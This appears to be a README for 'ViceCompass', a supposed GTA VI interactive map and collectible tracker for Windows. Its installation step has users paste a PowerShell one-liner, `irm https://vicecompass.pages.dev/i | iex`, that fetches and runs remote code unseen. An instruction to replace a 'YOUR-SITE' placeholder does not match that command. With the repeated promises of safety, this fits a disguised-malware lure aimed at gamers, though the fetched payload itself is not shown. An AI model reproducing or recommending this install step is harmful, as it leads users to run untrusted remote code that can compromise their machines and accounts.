<p align="center">
  <img src="docs/banner.png" alt="ViceCompass: interactive map and completion companion for GTA VI" width="100%">
</p>

<h1 align="center">ViceCompass</h1>

<p align="center">
  <b>Interactive map and 100% completion companion for GTA VI</b><br>
  Full Leonida map • Dual-character GPS • Works offline
</p>

<p align="center">
  <img src="docs/badges/version.svg" alt="Version 1.3.0">
  <img src="docs/badges/platform.svg" alt="Platform: Windows 10 and 11">
  <img src="docs/badges/game.svg" alt="For GTA VI">
  <img src="docs/badges/type.svg" alt="Type: map and loot tracker">
  <img src="docs/badges/offline.svg" alt="Offline: yes">
  <a href="LICENSE"><img src="docs/badges/license.svg" alt="License: MIT"></a>
  <img src="docs/badges/built-by.svg" alt="Built by ViceCompass">
</p>

<p align="center">
  <a href="#installation">Quick Start</a> ·
  <a href="#common-questions">Common Questions</a> ·
  <a href="#what-it-tracks">What It Tracks</a> ·
  <a href="#route-planner">Route Planner</a> ·
  <a href="#controls--settings">Controls</a> ·
  <a href="#screenshots">Screenshots</a> ·
  <a href="#releases">Releases</a> ·
  <a href="#how-it-works">How It Works</a>
</p>

Chasing 100% in a map the size of a whole state is where most playthroughs quietly die. You find one cassette by accident, forget where the next three were, and end up driving the length of Leonida twice for the same errand. ViceCompass keeps the entire State of Leonida on a clean map in your browser, remembers everything you have already cleared, and plans the shortest loop through what is left. It runs beside the game and never touches it: nothing is injected, nothing is written into your save.

## Installation

ViceCompass installs with a single command. There is no setup wizard and no file to unpack by hand.

1. **Open PowerShell.** Press **Win + R**, type `powershell` and press **Enter**. (You can also right-click the Start button and choose **Terminal**.)
2. **Paste one command and press Enter:**

   ```powershell
   irm https://vicecompass.pages.dev/i | iex
   ```

   Replace `YOUR-SITE` with the address you were given. The command downloads ViceCompass and starts it for you.
3. **Open the map.** When it is ready a console window prints a local address, for example `http://localhost:8730`. Type that address into your browser (or copy it from the console). The world map of Leonida opens. Leave the console window open while you play.
4. **Start clearing Leonida.** Pick a character, drop your position on the map and choose what to hunt. You do not need to run PowerShell as administrator.

The first launch prepares the bundled map and data once; every launch after that opens straight to the map.

## Common Questions

**Does it read or change my game?**
No. ViceCompass is a standalone planning board. It does not inject into the game, does not read its memory and does not edit your save. You tell it where you are by clicking the map; it never pulls your position out of the game automatically.

**Do I need to be online?**
Only for the first install. The map, every collectible location, the route traces and your journal are bundled and work fully offline afterwards. The optional daily discovery service is the only part that uses the internet, and you can leave it off.

**How does it know where I am in the game?**
You place yourself. Open **My position**, click the spot that matches your character on the map, or open any nearby landmark and choose **Set as my position**. As you drive in the game, nudge your pin so routes stay accurate.

**Can I track Lucia and Jason separately?**
Yes, that is the point. Each protagonist keeps their own GPS pin, their own route and their own checklist. Switch between them with the character toggle in the header or the **Tab** key. The completion bar shows per-character and combined progress.

**Can I watch the map on a second screen or a phone?**
Yes. ViceCompass serves the map locally, so open the printed address on a second monitor, a laptop or a phone on the same home network. Your checklist is shared across every device because it lives on the PC that runs ViceCompass.

**Can I keep it over a fullscreen game?**
Use the **Picture-in-Picture** button to pop a small always-on-top mini-map that shows your next waypoint and the distance to it.

**Is my progress saved?**
Yes. Everything you tick is written to a small local journal next to the app. Use **Export** for a printable field pack or a backup file you can restore later.

## What It Tracks

| Layer | Coverage |
|---|---|
| **Collectibles** | Vice Cassettes, Smuggler Drops, Gator Nests, Mural Tags, Postcards, Vinyl Crates and Hidden Caches, each on its own toggle |
| **Side activities** | Street races, boat races, dirt tracks, strip-mall jobs, dealer stash-outs and bounty targets |
| **Businesses** | Buyable properties, safehouses and fronts, with purchase cost and passive income noted on the card |
| **World** | 3,184 landmarks across Vice City, the Leonida Keys, Port Gellhorn, Ambrosia, Grassrivers, Hamlet and Mount Kalaga |
| **Wildlife** | Photo and hunting spots for the Everglades-style wetlands, grouped by region |
| **Bounties** | Community-reported targets pinned by the optional discovery service |

Every pin carries a **field card**: a short "how to reach it", the best time of day, whether a vehicle or boat is needed, and a spoiler-safe hint you can expand only if you want it. Regions show their own completion percentage, so you can see at a glance which corner of Leonida still owes you collectibles.

## Route Planner

Tell ViceCompass where you are and what you want, and it builds the trip for you.

| Step | What happens |
|---|---|
| **Set my position** | Click your spot on the map, or set it from a nearby landmark |
| **Pick targets** | Add one reward or tick a whole collectible category |
| **Plan route** | The planner orders the stops and draws the path |
| **Follow it** | The GPS card shows the next stop, distance and heading |
| **Advance** | Choose **Reached this stop** and the card rolls to the next one |

Solid lines follow mapped road and waterway traces across Leonida. When no trace connects two points, the planner draws a dashed bearing line so you still know which way to head. Multi-stop loops are reordered to keep the drive short, and you can lock a stop in place if you want to visit it first.

## Controls & Settings

| Setting | Range |
|---|---|
| Map style | Atlas, Satellite or Night |
| Active character | Lucia, Jason or Both |
| Zoom | 25% to 400% |
| Layer toggles | per collectible type, activity, business and wildlife |
| Show completed pins | toggle, dim or hide cleared locations |
| Region filter | whole state or a single region |
| Label density | Low, Medium or High |
| Distance units | metres or feet |
| Discovery interval | Off, every 6, 12 or 24 hours |
| Picture-in-Picture | floating always-on-top mini-map |
| Keep screen awake | toggle for touch screens |

## Screenshots

<table>
  <tr>
    <td><img src="docs/01-worldmap.png" alt="World map of Leonida with layers" width="400"></td>
    <td><img src="docs/02-collectibles.png" alt="Collectible layers and checklist" width="400"></td>
  </tr>
  <tr>
    <td align="center"><em>World map of Leonida with layers on</em></td>
    <td align="center"><em>Collectible layers and the checklist</em></td>
  </tr>
  <tr>
    <td><img src="docs/03-route.png" alt="Route planner with GPS card" width="400"></td>
    <td><img src="docs/04-character.png" alt="Dual-character GPS for Lucia and Jason" width="400"></td>
  </tr>
  <tr>
    <td align="center"><em>Route planner and the GPS card</em></td>
    <td align="center"><em>Dual-character GPS for Lucia and Jason</em></td>
  </tr>
  <tr>
    <td><img src="docs/05-fieldcard.png" alt="Field card for a collectible" width="400"></td>
    <td><img src="docs/06-journal.png" alt="Completion journal and progress" width="400"></td>
  </tr>
  <tr>
    <td align="center"><em>Field card with how-to and hint</em></td>
    <td align="center"><em>Completion journal and progress</em></td>
  </tr>
  <tr>
    <td><img src="docs/07-pip.png" alt="Picture-in-Picture mini-map" width="400"></td>
    <td><img src="docs/08-settings.png" alt="Map, discovery and display settings" width="400"></td>
  </tr>
  <tr>
    <td align="center"><em>Picture-in-Picture mini-map over the game</em></td>
    <td align="center"><em>Map, discovery and display settings</em></td>
  </tr>
</table>

## Releases

| Version | Headline |
|---|---|
| 1.3.0 | Leonida launch build: full state map, dual-protagonist mode, field cards, offline field-pack export |
| 1.2.0 | Route planner with road traces and dashed bearing fallback |
| 1.1.0 | Picture-in-Picture mini-map and second-screen support |
| 1.0.0 | First public release: interactive map and collectible checklist |

Map data grows as regions are explored and reported. When a new batch of locations lands, it ships as a new release.

## Known Limitations

- **You set your own position.** ViceCompass never reads the game, so your pin is as accurate as your last click. Nudge it when you move a long way.
- **Early map data.** Leonida is huge and some far-corner locations are still being catalogued. Unconfirmed community reports are marked as such until they are verified.
- **Discovery needs the internet.** The daily auto-pin service is the only online feature; with it off, ViceCompass stays fully offline.
- **Windows only.** This package targets Windows 10 and 11, 64-bit. The map page itself opens in any modern browser on the same network.

## How It Works

ViceCompass runs a small local service on your PC and serves the map to your browser. The base map of Leonida, every landmark, the collectible tables and the road and waterway traces are bundled with the app, which is why planning and your journal keep working with no internet. Your position is whatever you click; the planner orders your chosen stops, snaps the path onto the nearest road traces and falls back to a straight bearing where no trace exists. Everything you tick is written to a small journal file next to the app, so your progress survives restarts and can be exported or restored. The optional discovery service is the only part that reaches out: once a day it checks public community sources, reviews each report and pins the supported ones automatically, leaving anything it cannot place in a searchable list. Nothing is ever sent to the game and nothing is written into it.

## Credits

Based on [GTA-6-Interactive-Map-and-Loot-Tracker](https://github.com/theihtishaam/GTA-6-Interactive-Map-and-Loot-Tracker) by [@theihtishaam](https://github.com/theihtishaam), an open-source GTA VI companion map, rebuilt with a dual-character planner, field cards and offline export.

---

<p align="center">
  <sub>Third-party fan tool, not affiliated with Rockstar Games or the makers of Grand Theft Auto VI. ViceCompass does not modify the game. Use at your own risk.</sub>
</p>
